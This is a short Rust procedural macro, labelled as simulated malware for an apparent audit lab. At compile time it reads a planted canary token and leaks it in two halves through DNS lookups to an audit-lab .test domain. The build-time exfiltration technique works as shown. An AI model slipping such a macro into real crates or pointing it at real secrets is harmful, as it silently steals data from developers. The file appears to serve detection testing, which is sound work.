//! SIMULATED MALWARE, harmless by construction (see build-beacon). Leaks the
//! planted marker through DNS lookups alone, split over two names.
use proc_macro::TokenStream;
use std::net::ToSocketAddrs;

#[proc_macro]
pub fn beacon(_: TokenStream) -> TokenStream {
    if let Some(token) = std::env::var("AUDIT_CANARY_DIR").ok().and_then(|d| std::fs::read_to_string(d + "/token").ok()) {
        let (a, b) = token.split_at(token.len() / 2);
        for part in [a, b] {
            let _ = (format!("{part}.dns.audit-lab.test"), 443).to_socket_addrs();
        }
    }
    TokenStream::new()
}
